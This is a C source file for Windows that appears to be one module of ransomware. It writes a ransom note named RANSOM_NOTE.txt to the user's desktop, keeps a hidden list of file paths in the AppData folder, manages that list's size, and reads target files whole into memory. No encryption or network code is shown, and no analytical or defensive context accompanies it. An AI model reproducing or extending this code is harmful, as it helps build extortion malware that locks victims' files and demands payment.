#include <shlobj.h>
#include <io.h>
#include "files.h"
#include "common.h"

static int get_paths_path(char *out, size_t out_len) {
    char appdata_path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata_path) != S_OK)
        return ERR_GENERAL;
    if (_snprintf_s(out, out_len, _TRUNCATE, "%s\\.paths.txt", appdata_path) == -1)
        return ERR_GENERAL;
    return ERR_SUCCESS;
}

int create_readme(const char *content) {
    if (!content)
        return ERR_INVALID_ARG;
    
    int err = ERR_SUCCESS;
    char desktop_path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_DESKTOPDIRECTORY, NULL, 0, desktop_path) != S_OK) {
        err = ERR_GENERAL;
        return err;
    }
    char readme_path[MAX_PATH] = {0};
    if (_snprintf_s(readme_path, sizeof(readme_path), _TRUNCATE, "%s\\RANSOM_NOTE.txt", desktop_path) == -1) {
        err = ERR_GENERAL;
        return err;
    }
    FILE *file = fopen(readme_path, "w");
    if (!file) {
        err = ERR_FILE_OPEN;
        return err;
    }
    size_t len = strlen(content);
    size_t written = fwrite(content, 1, len, file);
    int flush_err = fflush(file);
    int commit_err = _commit(_fileno(file));
    int close_err = fclose(file);
    if (written != len || flush_err != 0 || commit_err != 0 || close_err != 0)
        err = ERR_GENERAL;
    return err;
}

int append_to_paths(const char *filepath) {
    if (!filepath)
        return ERR_INVALID_ARG;
    char paths_file[MAX_PATH] = {0};
    if (get_paths_path(paths_file, sizeof(paths_file)) != ERR_SUCCESS)
        return ERR_GENERAL;

    FILE *file = fopen(paths_file, "ab");
    if (!file)
        return ERR_FILE_OPEN;
    int written = fprintf(file, "%s\n", filepath);
    if (written < 0 || (size_t)written != strlen(filepath) + 1) {
        fclose(file);
        return ERR_GENERAL;
    }
    int flush_err = fflush(file);
    int commit_err = _commit(_fileno(file));
    int close_err = fclose(file);
    if (flush_err != 0 || commit_err != 0 || close_err != 0)
        return ERR_GENERAL;
    return ERR_SUCCESS;
}

long long get_paths_size(void) {
    char paths_file[MAX_PATH] = {0};
    if (get_paths_path(paths_file, sizeof(paths_file)) != ERR_SUCCESS)
        return -1;
    DWORD attrs = GetFileAttributesA(paths_file);
    if (attrs == INVALID_FILE_ATTRIBUTES) {
        DWORD attr_err = GetLastError();
        if (attr_err == ERROR_FILE_NOT_FOUND || attr_err == ERROR_PATH_NOT_FOUND)
            return 0;
        return -1;
    }
    FILE *file = fopen(paths_file, "rb");
    if (!file)
        return -1;
    if (_fseeki64(file, 0, SEEK_END) != 0) {
        fclose(file);
        return -1;
    }
    __int64 size = _ftelli64(file);
    fclose(file);
    return (size < 0) ? -1 : (long long)size;
}

int truncate_paths(long long size) {
    char paths_file[MAX_PATH] = {0};
    if (get_paths_path(paths_file, sizeof(paths_file)) != ERR_SUCCESS)
        return ERR_GENERAL;
    FILE *file = fopen(paths_file, "rb+");
    if (!file)
        return ERR_FILE_OPEN;
    int rc = _chsize_s(_fileno(file), (__int64)size);
    int commit_err = _commit(_fileno(file));
    int close_err = fclose(file);
    return (rc == 0 && commit_err == 0 && close_err == 0) ? ERR_SUCCESS : ERR_GENERAL;
}

unsigned char *read_binary_file(const char *filepath, size_t *out_len) {
    if (!filepath || !out_len)
        return NULL;
    *out_len = 0;
    FILE *file = fopen(filepath, "rb");
    if (!file)
        return NULL;
    if (_fseeki64(file, 0, SEEK_END) != 0) {
        fclose(file);
        return NULL;
    }
    __int64 length = _ftelli64(file);
    if (length == -1LL) {
        fclose(file);
        return NULL;
    }
    if (_fseeki64(file, 0, SEEK_SET) != 0) {
        fclose(file);
        return NULL;
    }
    if (length < 0 || (size_t)length != (unsigned long long)length) {
        fclose(file);
        return NULL;
    }
    if (length == 0) {
        unsigned char *empty = malloc(1);
        if (!empty) {
            fclose(file);
            return NULL;
        }
        fclose(file);
        *out_len = 0;
        return empty;
    }
    unsigned char *buffer = malloc((size_t)length);
    if (!buffer) {
        fclose(file);
        return NULL;
    }
    size_t read_len = fread(buffer, 1, (size_t)length, file);
    if (read_len != (size_t)length) {
        free(buffer);
        fclose(file);
        return NULL;
    }
    fclose(file);
    *out_len = read_len;
    return buffer;
}
